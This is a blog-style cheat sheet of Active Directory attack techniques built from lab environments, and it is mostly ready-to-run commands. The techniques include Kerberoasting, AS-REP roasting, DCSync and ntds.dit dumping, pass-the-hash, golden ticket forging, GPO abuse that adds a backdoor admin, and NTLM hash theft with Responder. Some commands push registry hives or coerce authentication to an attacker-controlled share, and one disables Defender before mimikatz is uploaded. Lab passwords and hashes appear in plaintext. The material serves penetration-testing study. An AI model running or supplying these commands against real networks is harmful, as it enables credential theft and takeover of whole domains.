---
title: "AD attacks"
date: 2026-12-24T08:01:57+01:00
updated: 2026-12-24T08:01:57+01:00
categories:
  - "Windows"
tags:
  - "Windows"
  - "AD attacks"
cover: /images/covers/windows.svg
permalink: posts/Windows/AD_attacks.html
layout: post
---

------------

### AD attacks-:

------------

### Abuse Resource-Based Constrained Delegation to Gain Unauthorized Access

--------------

- In Resource-Based Constrained Delegation (RBCD), we configure the target resource e.g. a database or file server to specify which service accounts are permitted to access it on behalf of users. For example, a database service can be set up to allow specific services, like a web service, to act on behalf of users through assigned security permissions.
- This differs from unconstrained and constrained delegation. With unconstrained delegation, service accounts with delegation enabled can access any resource on behalf of users. Similarly, with constrained delegation, service accounts with delegation enabled can access a specific list of resources.
- Requirement-:

```
BCD is configured by setting the msDS-AllowedToActOnBehalfOfOtherIdentity attribute.
This attribute specifies which service accounts or systems are permitted to act on behalf of users to access the target resource.
-To exploit this type of delegation, an attacker must gain access to an account with Write permissions on the targeted resource (computer object), such as GenericAll, GenericWrite, and WriteDACL.
```

- User `SUPPORT@SUPPORT.HTB` which the user I owned before is a member of a group called `SHARED SUPPORT ACCOUNTS@SUPPORT.HTB`. The group itself have full control to a computer called DC.SUPPORT.HTB, so in other words user SUPPORT have full control to DC.SUPPORT.HTB including write permission.
  
![image](https://github.com/user-attachments/assets/4b44f38a-49c4-45fb-b68f-ddf8a3f1442b)

- Exploiting with rbcd tool
- Impacket tool `[AddCOmputer]`Syntax to add a computer-:

```bash
addcomputer.py -computer-name 'password' -computer-pass 'password' -dc-ip [ip] '[domain]/[username]:[password]'
```

![image](https://github.com/user-attachments/assets/bc19a1ba-5325-444a-9a0d-803f1128bcf9)

- Then, we use the RBCD python script to add our new computer to the msds-allowedtoactonbehalfofotheridentity attribute list.[RBCD tool](https://github.com/AlteredSecurity/RBCD.git)

![image](https://github.com/user-attachments/assets/e916c933-d028-4a30-9580-1de27fdd9790)

- Syntax-:

```
python3 rbcd.py 10.10.11.174 -u [domain]\\[user] -p '[password]' -t DC -f [newly created computer]
```
![image](https://github.com/user-attachments/assets/4d39f81b-92fa-4ae4-9e0a-f6b6ab2757d9)

- Now, we have what it needs to request a service ticket; we will use the getST.py script from impacket instead of Rubeus to request the service ticket as administrator.

```bash
python3 getST.py -spn cifs/[object with unconstrained delegation over] -impersonate [user] -dc-ip [ip] '[domain]/[user]:[password]'
```

![image](https://github.com/user-attachments/assets/253b6ac4-0518-46c5-afc0-bdf8f9d90c10)

![image](https://github.com/user-attachments/assets/a4cb3279-56f8-4360-b567-7a5336a1a96c)

- When the ticket is issued, we can use by setting it to variable `KRB5CCNAME` for `impacket-psexec`.

Syntax-:

```bash
KRB5CCNAME=[ccache file name [endswith .ccache] impacket-psexec [domain]/[user]@[object] -k -no-pass
```

![image](https://github.com/user-attachments/assets/68bf410e-228d-4ade-9698-4afec915d1fb)

- Dumping the hashes with impacket-secretsdump-:
 - You can set the `KRB5CCNAME` as an environmental variable
   ```bash
   export KRB5CCNAME=$(pwd)/administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
   ```
  
- Syntax-:

```bash
impacket-secretsdump -k -target-ip [ip] [domain name]
```
![image](https://github.com/user-attachments/assets/bed765e7-218d-4e65-9afc-e0f156620534)

- Pass the hash with Evil-winrm -:

![image](https://github.com/user-attachments/assets/0f8af80b-c32a-4782-a63d-0f76e1e93cf7)

------------------------

### Reference

-----------------------

- [Unconstrained Resource Delegation](https://medium.com/r3d-buck3t/how-to-abuse-resource-based-constrained-delegation-to-gain-unauthorized-access-36ac8337dd5a)

---------------------

### Kerbroasting

---------------------

- Kerberoasting is a lateral movement/privilege escalation technique in Active Directory environments. This attack targets Service Principal Names (SPN) accounts.They are unique identifiers that uses Kerberos to map a service instance to a service account in which context the service is running.Domain accounts are often used to run services to overcome the network authentication limitations of built-in accounts such as NT AUTHORITY\LOCAL SERVICE. Any domain user can request a Kerberos ticket for any service account in the same domain. This is also possible across forest trusts if authentication is permitted across the trust boundary. All you need to perform a Kerberoasting attack is an account's cleartext password (or NTLM hash), a shell in the context of a domain user account, or SYSTEM level access on a domain-joined host.
- Service accounts are often configured with weak or reused password to simplify administration, and sometimes the password is the same as the username. If the password for a domain SQL Server service account is cracked, you are likely to find yourself as a local admin on multiple servers, if not Domain Admin. Even if cracking a ticket obtained via a Kerberoasting attack gives a low-privilege user account, we can use it to craft service tickets for the service specified in the SPN. For example, if the SPN is set to MSSQL/SRV01, we can access the MSSQL service as sysadmin, enable the xp_cmdshell extended procedure and gain code execution on the target SQL server.

--------------

### Steps(Kerberoasting with GetUserSPNs.py)

--------------

- Script-:

<img width="1908" height="563" alt="image" src="https://github.com/user-attachments/assets/efb28544-eabc-4517-8c5c-0d85e0f0bbf5" />

- We can start by just gathering a listing of SPNs in the domain. To do this, we will need a set of valid domain credentials and the IP address of a Domain Controller. We can authenticate to the Domain Controller with a cleartext password, NT password hash, or even a Kerberos ticket. For our purposes, we will use a password.
- Syntax-:

```bash
impacket-GetUserSPNs -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend
```

<img width="1905" height="749" alt="image" src="https://github.com/user-attachments/assets/a403fa2a-8463-4744-9a3a-d326329e8314" />

- Requesting a Single TGS ticket

```bash
impacket-GetUserSPNs -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend -request-user sqldev
```

<img width="1899" height="561" alt="image" src="https://github.com/user-attachments/assets/447270aa-9cb7-445e-b04b-c487c8f842de" />

- The next step is to crack with `hashcat`.

```bash
hashcat -m 13100 kerberoasted_sqldev /usr/share/wordlists/rockyou.txt
```
- Saving to an ouptut file

```bash
impacket-GetUserSPNs -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend -request-user sqldev -outputfile kerberoasted_sqldev
```

<img width="1905" height="396" alt="image" src="https://github.com/user-attachments/assets/4e9d65fa-7ae5-4cad-b251-35d16c8381d9" />

- Cracked with John-:

<img width="1100" height="259" alt="image" src="https://github.com/user-attachments/assets/edbab145-08c4-4002-b96a-64a509575a2f" />

- Requesting all users

```bash
impacket-GetUserSPNs -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend -request 
```

<img width="1894" height="977" alt="image" src="https://github.com/user-attachments/assets/2447936a-0e4d-4603-b3a2-7be2e6957913" />

- Sometimes the `impacket-GetUserSPNs` might be unable to get the tickets due to time. Simple fix-:

```bash
sudo faketime "$(rdate -n <domain-ip)" <binary>
```

- Kerbroasting with nxc-:

```bash
sudo faketime "$(sudo rdate -n 192.168.232.129)"  nxc ldap  192.168.232.129  -u 'stafani.ferdinanda' -p 'ncc1701' --kerberoast kerberoast.hashes
```

<img width="1736" height="736" alt="image" src="https://github.com/user-attachments/assets/8a1d9bdd-df75-4884-aa0c-2ae963a44afd" />

- Hashes type for kerberoast(Note that users are encrypted with user'spassword) -:

```
AES+PKDF2 ($krb5tgs$17$, $krb5tgs$18$)
RC+NTHASH (etype 23 ($krb5tgs$23$))
```
--------------

### Using Windows for kerberoasting( Semi Manual mode)

--------------

- Using [setspn](https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/cc731241(v=ws.11)) binary

```powershell
setspn -Q */*
```
<img width="912" height="691" alt="image" src="https://github.com/user-attachments/assets/cda09d4f-73a1-428c-8ead-c8033eb85d6c" />

- We will focus on user accounts and ignore the computer accounts returned by the tool. Using powershell to target a single user-:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433"
```

- Retrieving all tickets with `setspn.exe`

```powershell
setspn.exe -T INLANEFREIGHT.LOCAL -Q */* | Select-String '^CN' -Context 0,1 | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }
```

- Now that they are loaded, retrieve with mimikatz

<img width="768" height="220" alt="image" src="https://github.com/user-attachments/assets/3ed518dd-7e6a-4782-bd5c-a092f58595c4" />

- Commands-:

```mimikatz
base64 /out::true
kerberos::list /export
```

<img width="1012" height="544" alt="image" src="https://github.com/user-attachments/assets/0148115c-b4a8-4686-883f-88ef57d7c849" />

-----------

### Prepping it for cracking

------------

- If base64 encoded, decode first it base64
- Then, convert to tickets with `kirbi2john`

<img width="1897" height="865" alt="image" src="https://github.com/user-attachments/assets/2673e520-5ad1-4e24-a2b7-4699bf6e2c20" />

- Crack with `john`

<img width="1317" height="274" alt="image" src="https://github.com/user-attachments/assets/0f587cd6-f7d0-45c9-b550-408d3dfe83e3" />

- Modifying for hashcat

```bash
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' tickets.txt
```

- Using [Powerview](https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1) to capture the tickets

```powershell
Import-Module .\PowerView.ps1
Get-DomainUser * -spn | select samaccountname
```

<img width="837" height="294" alt="image" src="https://github.com/user-attachments/assets/5af90cd3-e960-4e1f-9af9-af7529ec1d48" />

- Targeting a specific user

```powershell
Get-DomainUser -Identity sqldev | Get-DomainSPNTicket -Format Hashcat
```
<img width="1199" height="621" alt="image" src="https://github.com/user-attachments/assets/f5332108-49e6-4f18-bf2f-5080cdce7843" />

- Exporting to csv format-:

```powershell
Get-DomainUser * -spn | Get-DomainSPNTicket -Format Hashcat | Export-csv .\powershell.csv -NoTypeInformation
```

<img width="1202" height="288" alt="image" src="https://github.com/user-attachments/assets/0097d3c9-2c34-4355-bc2d-12545fcc27bc" />

-------------

### Using Rubeus

---------------

- [Rubeus](https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/blob/master/Rubeus.exe)
- Getting all the stats and info

```powershell
.\Rubeus.exe kerberoast /stats
```

<img width="1200" height="604" alt="image" src="https://github.com/user-attachments/assets/a09d9852-c885-485f-8ae2-5658d4dfbd43" />

- Let's use Rubeus to request tickets for accounts with the admincount attribute set to 1. These would likely be high-value targets and worth our initial focus for offline cracking efforts with Hashcat. Be sure to specify the /nowrap flag so that the hash can be more easily copied down for offline cracking using Hashcat. Per the documentation, the ""/nowrap" flag prevents any base64 ticket blobs from being column wrapped for any function"; therefore, we won't have to worry about trimming white space or newlines before cracking with Hashcat.Using the `/nowrap` flag

```powershell
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
```

<img width="1198" height="682" alt="image" src="https://github.com/user-attachments/assets/477b0038-c4f1-450e-bc60-0475d76c3cac" />


---------------

### Other Encryption Types

---------------

- Kerberoasting tools typically request RC4 encryption when performing the attack and initiating TGS-REQ requests. This is because RC4 is weaker and easier to crack offline using tools such as Hashcat than other encryption algorithms such as AES-128 and AES-256. When performing Kerberoasting in most environments, we will retrieve hashes that begin with $krb5tgs$23$*, an RC4 (type 23) encrypted ticket. Sometimes we will receive an AES-256 (type 18) encrypted hash or hash that begins with $krb5tgs$18$*. While it is possible to crack AES-128 (type 17) and AES-256 (type 18) TGS tickets using Hashcat, it will typically be significantly more time consuming than cracking an RC4 (type 23) encrypted ticket, but still possible especially if a weak password is chosen. Let's walk through an example.
- Requesting a ticket for user `testspn`

```powershell
.\Rubeus.exe kerberoast /user:testspn /nowrap
```

- Checking supported hash type with `Powerview`, `msds-supportedencryptiontypes` is set to `AES 128/256`

```powershell
Get-DomainUser testspn -Properties samaccountname,serviceprincipalname,msds-supportedencryptiontypes
```
<img width="1196" height="112" alt="image" src="https://github.com/user-attachments/assets/aac9ff57-1313-46b0-be41-d4ba7f52fe24" />

- Use `/tgtdeleg` to request for only RC4 encryption hash (type 23)-:

```powershell
 .\Rubeus.exe kerberoast /user:testspn /nowrap /tgtdeleg
```

<img width="1222" height="700" alt="image" src="https://github.com/user-attachments/assets/d3f19e6b-cd11-46f6-b6ff-d9af3b434328" />

--------------

### ASREP roasting

---------------

- AS-REP Roasting is an Active Directory attack technique that targets user accounts configured without Kerberos pre-authentication. When pre-authentication is disabled, an attacker may be able to request authentication response material for the account and attempt to crack the encrypted response offline.Nxc

```bash
nxc ldap  192.168.232.129  -u valid_ad_username -p '' --asreproast valid_asrep_roast.txt
```

<img width="1894" height="376" alt="image" src="https://github.com/user-attachments/assets/11f68f6e-f996-416d-b792-01374c870e3b" />

- Using `impacket-GETNPUsers`-:

```bash
impacket-GetNPUsers cs.org/ -usersfile valid_ad_username -dc-ip 192.168.232.129 -request -format john
```

<img width="1900" height="855" alt="image" src="https://github.com/user-attachments/assets/05df868a-3178-4016-b38d-319e451d9006" />

- Cracking with `john`-:

<img width="1424" height="300" alt="image" src="https://github.com/user-attachments/assets/aa3c4e97-c71a-4113-823d-b63c8bebe4f9" />


---------------

### Pass the ticket

----------------

- Request a ticket for ServicePrincipal with-:

```bash
impacket-getTGT -dc-ip 192.168.232.129 'cs.org/stafani.ferdinanda:ncc1701' -debug
```

<img width="954" height="211" alt="image" src="https://github.com/user-attachments/assets/b45cf6d0-056b-423a-aa2c-4cd849a02d0e" />

- Setting the ticket `.ccache` for easy login-:

```bash
export KRB5CCNAME=/home/sensei/AD/lab/stafani.ferdinanda.ccache
```
-----------

### DCSync Attack

-------------

- The DCSync permission implies having these permissions over the domain itself: DS-Replication-Get-Changes, Replicating Directory Changes All and Replicating Directory Changes In Filtered Set
- Notes-:
 - The DCSync attack simulates the behavior of a Domain Controller and asks other Domain Controllers to replicate information using the Directory Replication Service Remote Protocol (MS-DRSR). Because MS-DRSR is a valid and necessary function of Active Directory, it cannot be turned off or disabled.
 - By default only Domain Admins, Enterprise Admins, Administrators, and Domain Controllers groups have the required privileges.
 - In practice, full DCSync needs DS-Replication-Get-Changes + DS-Replication-Get-Changes-All on the domain naming context. DS-Replication-Get-Changes-In-Filtered-Set is commonly delegated together with them, but on its own it is more relevant for syncing confidential / RODC-filtered attributes (for example legacy LAPS-style secrets) than for a full krbtgt dump
 - If any account passwords are stored with reversible encryption, an option is available in Mimikatz to return the password in clear text.

- Spotting with bloodhound-:

<img width="1633" height="809" alt="image" src="https://github.com/user-attachments/assets/52c036ee-b241-4ffe-b91d-5d68bd918d2b" />

- Attacking remotely-:

```bash
impacket-secretsdump  -just-dc mag.bekki:ncc1701@192.168.232.129 -outputfile dcsync_hashes
```

<img width="967" height="336" alt="image" src="https://github.com/user-attachments/assets/5d3a517e-b5b5-42b1-8dc2-f0b4f7d00257" />

- Dumping locally-:

```cmd
.\mimikatz.exe
lsadump::dcsync /user:Administrator /domain:cs.org
```
- Others

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

---------------

### Pass the hash with pth-winexe

---------------

- Pass the hash-:

```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:57c5a5bc7c0e1f98e9c9d81161e74c44 Administrator@192.168.232.129
```

<img width="1339" height="400" alt="image" src="https://github.com/user-attachments/assets/5c37d770-99bc-4ffb-8f34-a5e5804d71c6" />

- Transfer files=:

```bash

#Disabling windows real time protection
powershell.exe -c "Set-MpPreference -DisableRealtimeMonitoring $true"
C:\Windows\system32> lput mimikatz.exe
[*] Uploading mimikatz.exe to ADMIN$\/
C:\Windows\system32> cd C:\windows
C:\Windows> dir /b mimikatz.exe
mimikatz.exe
```
<img width="465" height="183" alt="image" src="https://github.com/user-attachments/assets/be80f534-fdd0-41fd-a1f4-f83a93ba5b0a" />

-----------------

### Sign in with another user

-----------------

- Use `runas`-:

```cmd
runas /netonly /user:yourdomain\TargetUser cmd.exe
```

----------------

### Abusing Users in Backup Operators

-----------------

- Members of the Backup Operators group possess SeBackupPrivilege and SeRestorePrivilege, which let them bypass normal file permissions to read protected system files. If the compromised user is also part of the Remote Management Users group, you can connect directly to the target via WinRM (using tools like evil-winrm) to run the exploitation chain interactively.

- User `stephanie.clara` is a member of that group.

<img width="792" height="347" alt="image" src="https://github.com/user-attachments/assets/e56b8c73-5ab1-430b-aec3-938d95a3942c" />

- Exploit [here](https://github.com/giuliano108/SeBackupPrivilege) -:

```pwsh
#Importing both dlls from the repo using powershell
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
```

- ntds.dit is the Active Directory database file located at C:\Windows\NTDS\ntds.dit. Even with SeBackupPrivilege, the file cannot be directly copied while the NTDS service is running because it is exclusively locked by the Extensible Storage Engine. The solution is to use the Volume Shadow Copy Service (VSS) to create a point-in-time snapshot of the C: volume, then read ntds.dit from the snapshot.
- DiskShadow.exe is a Microsoft-signed tool built into Windows Server that automates VSS operations using a script file. Create with kali

```bash
bash -c "echo -ne 'set context persistent nowriters\nadd volume c: alias raj\ncreate expose %raj% z:' > backup.dsh;unix2dos backup.dsh"
```
- Create a directory in `C:\`-:

<img width="984" height="462" alt="image" src="https://github.com/user-attachments/assets/239e03ec-151a-4c93-aa0f-9a4fdca8fc8d" />

- Then, run which  creates a shadow copy is now accessible at Z:\. This is an exact read-only clone of C: at the moment of snapshot creation, bypassing all file locks held by running services.-:

```pwsh
#disk shadow to create a shadow copy
diskshadow /s backup.dsh
```

<img width="1162" height="715" alt="image" src="https://github.com/user-attachments/assets/85a88a22-c873-4ee1-a6f3-5154514306fd" />

- Then, robocopy to finish it save it-:

```powershell
robocopy /b z:\windows\ntds . ntds.dit
```

<img width="955" height="359" alt="image" src="https://github.com/user-attachments/assets/62d01297-7eaf-4668-9e53-886251136120" />

- Lastly, you need to save the PEK, The ntds.dit is encrypted with the PEK (Password Encryption Key), which itself is protected by the boot key (SysKey) stored in the SYSTEM registry hive. Without this hive, the hashes cannot be decrypted. Save it to disk:

```powershell
reg save hklm\system c:\Temp\system
```

- Dumping with `impacket-secretsdump`-:

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

<img width="1048" height="479" alt="image" src="https://github.com/user-attachments/assets/9a57c3b8-d6df-4c5e-8086-c2f2dfee273c" />


- Or use nxc's `backup_operator`-:

```bash
nxc smb 192.168.232.129  -d cs.org -u "stephanie.clara"  -p 'ncc1701' -M backup_operator
```

<img width="1858" height="516" alt="image" src="https://github.com/user-attachments/assets/ab92e403-dad4-439f-be95-f1a91ad8f26e" />

- Or `impacket-reg`
- Set up an smbshare

```
impacket-smbserver share $(pwd) -smb2support
```
<img width="734" height="182" alt="image" src="https://github.com/user-attachments/assets/ac17e312-1d5d-4391-9613-ef3b1a89bfc6" />

- Exploiting it-:

```bash
impacket-reg "cs.org"/"stephanie.clara":"password"@"192.168.232.129" backup -o '\\192.168.232.130\share'
```

<img width="1079" height="309" alt="image" src="https://github.com/user-attachments/assets/eaa4ce58-b71d-403c-bf5d-93d8f6d174f0" />

-----------------

### Grabbing ntds with nxc

-------------------

- Command-:

```bash
nxc smb  10.1.129.131 -d dc01.martini.bars -u 'athena.t0' -p '1dirtymartini' --ntds --user krbtgt
```

<img width="1904" height="242" alt="image" src="https://github.com/user-attachments/assets/f7e01e43-4954-49ef-bbb1-e77fade8094b" />

- Forging a golden ticket with krbtgt-:

>A Golden Ticket attack consists of the creation of a legitimate Ticket Granting Ticket (TGT) impersonating any user through the use of the NTLM hash of the Active Directory (AD) krbtgt account. This technique is particularly advantageous because it enables access to any service or machine within the domain as the impersonated user. It’s crucial to remember that the krbtgt account’s credentials are never automatically updated.To acquire the NTLM hash of the krbtgt account, various methods can be employed. It can be extracted from the Local Security Authority Subsystem Service (LSASS) process or the NT Directory Services (NTDS.dit) file located on any Domain Controller (DC) within the domain. Furthermore, executing a DCsync attack is another strategy to obtain this NTLM hash, which can be performed using tools such as the lsadump::dcsync module in Mimikatz or the secretsdump.py script by Impacket. It’s important to underscore that to undertake these operations, domain admin privileges or a similar level of access is typically required.[2]

- Finding Domain sids-:

```pwsh
Get-ADDomain | Select-Object -ExpandProperty DomainSID
```

<img width="990" height="137" alt="image" src="https://github.com/user-attachments/assets/1a9da912-59ce-46ac-8313-31fb3475542e" />

- Crafting it with `impacket-ticketer`-:

```bash
impacket-ticketer -nthash 22ebc290e67668629c8d0812662a9c51  -domain-sid S-1-5-21-3716536509-2861296316-2740169710   -domain dry.martini.bars Administrator
```

-----------------

### Exploiting Machine quota for user

----------------

-  Only `Domain Admins` accounts should be able to create Computer accounts and it is limited to `10` for admins and `0` for users.
-  Checking it out with `nxc`-:

```bash
nxc ldap -u "dev" -p "password" -dc-ip dc01.papa.local -M maq
```

<img width="1556" height="205" alt="image" src="https://github.com/user-attachments/assets/00b60706-8a4f-4bf5-a2ee-b001750e9d4e" />

- It is created by making a request to the domain controller.

```bash
impacket-addcomputer -computer-name 'ControlledComputer$' -computer-pass 'ComputerPassword' -dc-host DC01 -domain-netbios domain 'domain.local/user1:complexpassword'
```

<img width="1678" height="152" alt="image" src="https://github.com/user-attachments/assets/4c71d3be-f677-4cfc-b980-3b0f2180edea" />

-----------

### Pre 2k AD configurations

-----------

- Pre2K Active Directory misconfigurations (short for “Pre-Windows 2000”) often stem from overlooked legacy settings in Windows environments. Common issues include enabling NTLM or SMBv1 for backward compatibility, leaving Pre-Windows 2000 accounts active, and neglecting proper account cleanup. These misconfigurations, when combined with weak permissions, can expose domains to privilege escalation and unauthorized access.
- Using `pre2k` and `nxc` to exploit-:

 - Using NXC-:

```
nxc ldap 192.168.130.136 -u "dev" -p "password" -M pre2k
```
<img width="1689" height="255" alt="image" src="https://github.com/user-attachments/assets/16a24b8a-6f4f-4f0b-b57a-8441a699ad53" />

- Exploitation( We cannot login)-:

<img width="1661" height="132" alt="image" src="https://github.com/user-attachments/assets/0a6d868b-4808-461c-81ac-3e24863f8542" />

- The error “STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT” indicates a computer is unable to log on to the domain because it does not have the necessary trust relationship set up with the Active Directory domain. This issue usually occurs when the system misconfigures the computer account, deactivates it, or allows the password to fall out of sync with the domain controller.Therefore, we can change the password and reattempt to connect with the new password.
- Then, we'll change it using `impacket-changepasswd` tool-:

```bash
impacket-changepasswd ignite.local/DEMO$@192.168.1.48 -newpass 'Password@987' -p rpc-samr
```

<img width="985" height="226" alt="image" src="https://github.com/user-attachments/assets/bdc74a69-7eb2-47d6-acb3-fffd2cfa2431" />

-----------------

### Exploiting Group Policy Objects

-------------------

- Bloodhound

<img width="1279" height="671" alt="image" src="https://github.com/user-attachments/assets/c62a81e6-1c38-4b3e-a08d-b28c9a95a1c8" />

- Exploiting with `pygpoabuse`-:

```bash
pygpoabuse 'papa.local/dev:password' -gpo-id 'AD57560C-6272-4088-892B-C0A7D6D874D9' -command 'net user secret Password123! /add && net localgroup administrators secret /add' -v
```

<img width="1886" height="142" alt="image" src="https://github.com/user-attachments/assets/89542522-91a9-4bad-973e-e2d2993e1548" />

- Proof of creation-:

<img width="1753" height="245" alt="image" src="https://github.com/user-attachments/assets/2545aeb5-4e14-45c1-bb18-c6362229fa99" />

----------------

### Unconstrained Delegation
----------------

- Find a user with unconstrained delegation-:

```bash
impacket-findDelegation 'papa.local/delegation_user'  -dc-ip 192.168.130.136  -hashes aad3b435b51404eeaad3b435b51404ee:4a5d8fb255b44f32cf2831a488b3afb1
```

<img width="1577" height="310" alt="image" src="https://github.com/user-attachments/assets/0167403c-069e-43b4-9622-b4451142db11" />

- Add a Service Principal Name to the user if it doesn't exist-:

```bash
addspn -u papa.local\\delegation_user -p 'aad3b435b51404eeaad3b435b51404ee:4a5d8fb255b44f32cf2831a488b3afb1' -s papa.local/delegated_user.papa.local --target-type samname 192.168.130.136
```
<img width="1908" height="188" alt="image" src="https://github.com/user-attachments/assets/558fdb38-95e3-4b33-a613-640f98fd2eff" />

- Testing SPN existence with `pywerview`-:

```bash
pywerview get-netuser -d papa.local -u delegation_user --hashes 'aad3b435b51404eeaad3b435b51404ee:4a5d8fb255b44f32cf2831a488b3afb1' -t 192.168.130.136 --unconstrained
```

<img width="1713" height="811" alt="image" src="https://github.com/user-attachments/assets/43324c19-a46a-4c8c-badd-db7653b6d310" />

- Add attacker's ip to DNS entries, make sure the `-r` is the new spn

```bash
python3 dnstool.py -u papa.local\\delegation_user -p 'aad3b435b51404eeaad3b435b51404ee:4a5d8fb255b44f32cf2831a488b3afb1' -r delegated_user.papa.local -a add --allow-multiple -d 192.168.130.132 192.168.130.136
```
<img width="1871" height="191" alt="image" src="https://github.com/user-attachments/assets/4c76fbeb-092a-433f-bb2c-a0d9b3d4bc99" />


- 

-----------------

### Timeroasting

------------------

- Domain-joined computers typically synchronize their clocks using the Network Time Protocol (NTP), with a Domain Controller (DC) acting as the time source. However, traditional NTP lacks authentication, making it vulnerable to man-in-the-middle (MitM) attacks where an adversary could spoof responses and manipulate the client’s system time.
- Unauth Timeroast with [script](https://github.com/The-Viper-One/Invoke-AuthenticatedTimeRoast)-:

```bash
python3 timeroast.py papa.local
```

<img width="1324" height="184" alt="image" src="https://github.com/user-attachments/assets/32c01f9d-df68-475a-8d3f-f67e90651c68" />

- Authenticated is 10x faster as it reduces the time to resolve RID. Firstly, when authenticated, we can resolve RIDs to hostnames automatically. This significantly simplifies attribution — allowing us to map each SNTP hash back to the corresponding computer account in Active Directory.

```powershell
Import-Module .\Invoke-AuthenticatedTimeRoast.ps1
Invoke-AuthenticatedTimeRoast  -DomainController "dc01.papa.local"
```

<img width="1538" height="218" alt="image" src="https://github.com/user-attachments/assets/c5a7e7e6-5bb6-4e74-96c9-f23d3b40195a" />

- Cracking it with hashcat-:

```bash
hashcat -m 31300 -a 0 -O timeroast_hashes /home/sensei/rockyou.txt --username
```

-----------------------------

### Exploiting ReadGMSAPASSWORD

------------------

- ReadGMSAPassword Attack is a technique where attackers abuse misconfigured Group Managed Service Accounts (gMSA) to retrieve their passwords. In Active Directory, ReadGMSAPassword should only be granted to specific systems.. However, if these permissions are misconfigured, an attacker with access to a machine that can query the gMSA password can extract it and use it to authenticate as that service account. Once obtained, the gMSA credentials can be used for lateral movement, privilege escalation, and persistence within the domain. This method is widely known as the ReadGMSAPassword attack and is part of a broader category of credential abuse techniques. Moreover, attackers can also perform Pass-the-Hash (PtH) or Overpass-the-Hash attacks using the extracted NT hash of the gMSA password, allowing them to impersonate the account and access other network resources. Therefore, properly securing gMSA permissions and monitoring account access is crucial to preventing this attack.

<img width="1208" height="692" alt="image" src="https://github.com/user-attachments/assets/18f2a909-6169-46ff-b63c-08bdac4b2f2e" />

- With nxc

```bash
nxc ldap dc01.kitsune.local -u pebble -p "PebbleIs47\!" --gmsa
```

<img width="1680" height="169" alt="image" src="https://github.com/user-attachments/assets/dc3d5ea0-c649-4363-bd11-22d534200e77" />

-------------

### NTLM theft

-------------

- Set up responder-:

```bash
sudo responder -i tun0
```

<img width="1140" height="619" alt="image" src="https://github.com/user-attachments/assets/c664ffd2-f3ae-45c3-8915-df169ef4492f" />

- Generate file with `ntlm_theft.py`-:

```bash
ntlm_theft -g all -s 10.200.146.61 -f project
```

<img width="780" height="692" alt="image" src="https://github.com/user-attachments/assets/1fca7fc8-6e8b-46e3-9004-c7c63a59c48a" />

- Upload and get the hash-:

<img width="1910" height="470" alt="image" src="https://github.com/user-attachments/assets/f90c9313-30ba-4a0c-98a9-7d179275533f" />

---------------

using `xp_dirtree` to steal an hash

---------------

- Set up responder-:

```bash
sudo responder -i tun0
```

- Force connect to our share in `impacket-mssqlclient`-:

```bash
EXEC xp_dirtree '\\10.200.146.61\share';
```

```bash
impacket-mssqlclient 'svc_mssql:0xB1rdWasHere!'@SG-DC01.shadowgate.local -windows-auth
```

- Responder-:

<img width="1915" height="385" alt="image" src="https://github.com/user-attachments/assets/dccf48a0-cae1-4f08-b628-6561b922f5a9" />


-----------------

### Exploiting WRITE DACL over a domain

-----------------

- User `braun` has `writedacl` over the domain.

<img width="1095" height="784" alt="image" src="https://github.com/user-attachments/assets/38d43ec2-3508-4241-b595-419d6552eacf" />

- Use bloody-ad to grant dcysnc powers-:

```bash
bloodyad -k -d sern.local -u 'braun' -p 'ILov3CRTBr4unTube!' --host DC01.sern.local add dcsync 'braun'
```

<img width="1155" height="97" alt="image" src="https://github.com/user-attachments/assets/26c7d50c-98e2-4284-99dd-ba63d6ffd5c4" />

- Dump with impacket-secretsdump

----------------
